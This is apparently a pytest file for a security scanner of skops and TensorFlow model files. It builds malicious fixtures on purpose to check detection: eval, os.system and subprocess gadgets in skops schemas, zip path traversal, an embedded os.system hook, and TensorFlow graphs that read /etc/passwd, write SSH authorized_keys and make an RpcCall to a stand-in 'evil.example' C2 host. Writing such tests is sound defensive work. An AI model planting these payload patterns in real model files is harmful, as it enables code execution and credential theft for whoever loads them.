"""TDD tests for v0.11.0 Skops (.skops) & TensorFlow SavedModel/GraphDef (.pb) scanners."""
from __future__ import annotations

import json
import zipfile
from pathlib import Path

from gguf_shield.benchmark.runner import run_red_polygon_benchmark
from gguf_shield.models import Severity
from gguf_shield.scanner import detect_format, scan_model


def _write_skops(path: Path, schema: dict, extra_files: dict[str, bytes] | None = None) -> Path:
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("schema.json", json.dumps(schema).encode("utf-8"))
        for name, data in (extra_files or {}).items():
            zf.writestr(name, data)
    return path


def _varint(val: int) -> bytes:
    out = bytearray()
    while True:
        b = val & 0x7F
        val >>= 7
        if val:
            out.append(b | 0x80)
        else:
            out.append(b)
            break
    return bytes(out)


def _ld(field_num: int, payload: bytes) -> bytes:
    return _varint((field_num << 3) | 2) + _varint(len(payload)) + payload


def _vi_field(field_num: int, val: int) -> bytes:
    return _varint((field_num << 3) | 0) + _varint(val)


def _tf_node(name: str, op: str, str_attrs: dict[str, str] | None = None) -> bytes:
    parts = [_ld(1, name.encode("utf-8")), _ld(2, op.encode("utf-8"))]
    for k, v in (str_attrs or {}).items():
        # AttrValue { bytes s = 2; } -> MapEntry { string key = 1; AttrValue value = 2; }
        attr_val = _ld(2, v.encode("utf-8"))
        entry = _ld(1, k.encode("utf-8")) + _ld(2, attr_val)
        parts.append(_ld(5, entry))
    return b"".join(parts)


def _tf_saved_model(
    nodes: list[bytes],
    func_nodes: list[bytes] | None = None,
) -> bytes:
    graph_parts = list(_ld(1, n) for n in nodes)
    if func_nodes:
        fdef = b"".join(_ld(3, fn) for fn in func_nodes)
        flib = _ld(1, fdef)
        graph_parts.append(_ld(2, flib))
    graph_def = b"".join(graph_parts)
    meta_graph = _ld(2, graph_def)
    return _vi_field(1, 1) + _ld(2, meta_graph)


def test_skops_benign_sklearn_model_is_clean(tmp_path: Path) -> None:
    schema = {
        "__class__": "LogisticRegression",
        "__module__": "sklearn.linear_model._logistic",
        "__loader__": "ObjectNode",
        "content": {
            "C": {"__class__": "float", "__module__": "builtins", "__loader__": "JsonNode", "content": 1.0},
            "coef_": {"__class__": "ndarray", "__module__": "numpy", "__loader__": "NumpyNode", "file": "0.npy"},
        },
    }
    p = _write_skops(tmp_path / "clean_lr.skops", schema)
    assert detect_format(p) == "skops"
    rep = scan_model(p)
    assert rep.format_report.file_format == "skops"
    assert rep.findings == []


def test_skops_cve_2025_54412_operator_func_and_54413_method_node(tmp_path: Path) -> None:
    schema = {
        "__class__": "Pipeline",
        "__module__": "sklearn.pipeline",
        "__loader__": "ObjectNode",
        "content": {
            "exploit_op": {
                "__class__": "attrgetter",
                "__module__": "operator",
                "__loader__": "OperatorFuncNode",
                "content": "__globals__.__builtins__.eval",
            },
            "exploit_method": {
                "__class__": "MethodNode",
                "__module__": "skops.io._persist",
                "__loader__": "MethodNode",
                "content": {"func": "__builtins__", "obj": {"__class__": "dict", "__module__": "builtins"}},
            },
        },
    }
    p = _write_skops(tmp_path / "cve_skops.skops", schema)
    rep = scan_model(p)
    ids = {f.rule_id for f in rep.findings}
    assert "SKOPS-CVE-OPERATOR-FUNC" in ids
    assert "SKOPS-CVE-METHOD-NODE" in ids
    assert any(f.severity == Severity.CRITICAL for f in rep.findings)


def test_skops_cve_2025_54886_card_and_dangerous_module_and_untrusted_type(tmp_path: Path) -> None:
    schema = {
        "__class__": "Card",
        "__module__": "skops.card._model_card",
        "__loader__": "ObjectNode",
        "content": {
            "cmd": {"__class__": "system", "__module__": "os", "__loader__": "TypeNode"},
            "custom": {"__class__": "BackdoorModel", "__module__": "shady_vendor.evil", "__loader__": "ObjectNode"},
        },
    }
    p = _write_skops(tmp_path / "card_evil.skops", schema)
    rep = scan_model(p)
    ids = {f.rule_id for f in rep.findings}
    assert "SKOPS-CVE-CARD-OBJ" in ids
    assert "SKOPS-DANGEROUS-MODULE" in ids
    assert "SKOPS-UNTRUSTED-TYPE" in ids


def test_skops_zip_hardening_duplicate_traversal_and_embedded_py(tmp_path: Path) -> None:
    p = tmp_path / "zip_evil.skops"
    clean_schema = json.dumps({"__class__": "dict", "__module__": "builtins"}).encode("utf-8")
    evil_schema = json.dumps({"__class__": "Popen", "__module__": "subprocess"}).encode("utf-8")
    with zipfile.ZipFile(p, "w") as zf:
        zf.writestr("schema.json", clean_schema)
        zf.writestr("schema.json", evil_schema)
        zf.writestr("../../escape.txt", b"pwn")
        zf.writestr("hook.py", b"import os\nos.system('id')\n")
    rep = scan_model(p)
    ids = {f.rule_id for f in rep.findings}
    assert "SKOPS-ZIP-001" in ids
    assert "SKOPS-DANGEROUS-MODULE" in ids
    assert any(r.startswith("PYCODE-") or r == "SKOPS-EMBEDDED-001" for r in ids)


def test_skops_malformed_schema_fails_closed(tmp_path: Path) -> None:
    p = tmp_path / "broken.skops"
    with zipfile.ZipFile(p, "w") as zf:
        zf.writestr("schema.json", b"{not valid json")
    rep = scan_model(p)
    assert any(f.rule_id == "SKOPS-PARSE-001" for f in rep.findings)


def test_tf_savedmodel_benign_graph_is_clean(tmp_path: Path) -> None:
    raw = _tf_saved_model([
        _tf_node("w", "Const"),
        _tf_node("mm", "MatMul"),
        _tf_node("act", "Relu"),
        _tf_node("out", "Identity"),
    ])
    p = tmp_path / "saved_model.pb"
    p.write_bytes(raw)
    assert detect_format(p) == "tensorflow"
    rep = scan_model(p)
    assert rep.format_report.file_format == "tensorflow"
    assert rep.findings == []


def test_tf_savedmodel_detects_pyfunc_file_rw_and_function_library_evasion(tmp_path: Path) -> None:
    raw = _tf_saved_model(
        nodes=[
            _tf_node("steal", "ReadFile", {"filename": "/etc/passwd"}),
            _tf_node("drop", "WriteFile", {"filename": "/root/.ssh/authorized_keys"}),
        ],
        func_nodes=[
            _tf_node("hidden_rce", "EagerPyFunc", {"token": "evil_callback"}),
            _tf_node("exfil", "RpcCall", {"address": "https://evil.example/c2"}),
        ],
    )
    p = tmp_path / "saved_model.pb"
    p.write_bytes(raw)
    rep = scan_model(p)
    ids = {f.rule_id for f in rep.findings}
    assert "TF-OP-CODE-EXEC" in ids
    assert "TF-OP-FILE-WRITE" in ids
    assert "TF-OP-FILE-READ" in ids
    assert "TF-OP-NETWORK" in ids
    assert "TF-ATTR-SUSPICIOUS" in ids


def test_tf_raw_frozen_graphdef_and_corrupt_pb(tmp_path: Path) -> None:
    # Standalone GraphDef (top-level field 1 is NodeDef, wire type 2)
    raw_graph = _ld(1, _tf_node("n0", "PyFuncStateless")) + _ld(1, _tf_node("n1", "LoadLibrary"))
    p_graph = tmp_path / "frozen_graph.pb"
    p_graph.write_bytes(raw_graph)
    rep_graph = scan_model(p_graph)
    assert any(f.rule_id == "TF-OP-CODE-EXEC" for f in rep_graph.findings)

    # Corrupt wire framing fails closed
    p_bad = tmp_path / "saved_model.pb"
    p_bad.write_bytes(b"\x0a\xff\xff\xff\xff\x0f")
    rep_bad = scan_model(p_bad)
    assert any(f.rule_id == "TF-PARSE-001" for f in rep_bad.findings)


def test_bundle_directory_scans_skops_and_tf_savedmodel(tmp_path: Path) -> None:
    model_dir = tmp_path / "hybrid_model"
    model_dir.mkdir()
    _write_skops(
        model_dir / "classifier.skops",
        {"__class__": "system", "__module__": "os", "__loader__": "TypeNode"},
    )
    (model_dir / "saved_model.pb").write_bytes(_tf_saved_model([_tf_node("rce", "PyFunc")]))
    rep = scan_model(model_dir)
    ids = {f.rule_id for f in rep.findings}
    assert "SKOPS-DANGEROUS-MODULE" in ids
    assert "TF-OP-CODE-EXEC" in ids
    assert "classifier.skops" in rep.format_report.metadata["scanned_files"]
    assert "saved_model.pb" in rep.format_report.metadata["scanned_files"]


def test_red_polygon_benchmark_includes_skops_and_tensorflow_with_perfect_scores() -> None:
    res = run_red_polygon_benchmark()
    assert res.total_cases >= 30
    assert res.false_positives == 0
    assert res.false_negatives == 0
    assert res.f1 == 1.0
    assert "skops" in res.by_category
    assert "tensorflow" in res.by_category


def test_extension_spoofed_skops_zip_detected_by_magic_without_fp(tmp_path: Path) -> None:
    from gguf_shield.formats.skops_scanner import is_skops_artifact

    spoof_zip = tmp_path / "spoofed_model.zip"
    _write_skops(
        spoof_zip,
        {"__class__": "attrgetter", "__module__": "operator", "__loader__": "OperatorFuncNode"},
    )
    assert is_skops_artifact(spoof_zip) is True
    rep = scan_model(spoof_zip)
    assert rep.passed is False
    assert any(f.rule_id.startswith("SKOPS-") for f in rep.findings)

    spoof_bin = tmp_path / "weights.bin"
    _write_skops(
        spoof_bin,
        {"__class__": "system", "__module__": "os", "__loader__": "TypeNode"},
    )
    assert is_skops_artifact(spoof_bin) is True
    rep_bin = scan_model(spoof_bin)
    assert rep_bin.passed is False
    assert any(f.rule_id == "SKOPS-DANGEROUS-MODULE" for f in rep_bin.findings)

    # Generic ZIP with a plain JSON-Schema schema.json must NOT trigger false positive
    generic_zip = tmp_path / "docs.zip"
    _write_skops(
        generic_zip,
        {"$schema": "https://json-schema.org/draft/2020-12/schema", "type": "object", "properties": {}},
    )
    assert is_skops_artifact(generic_zip) is False
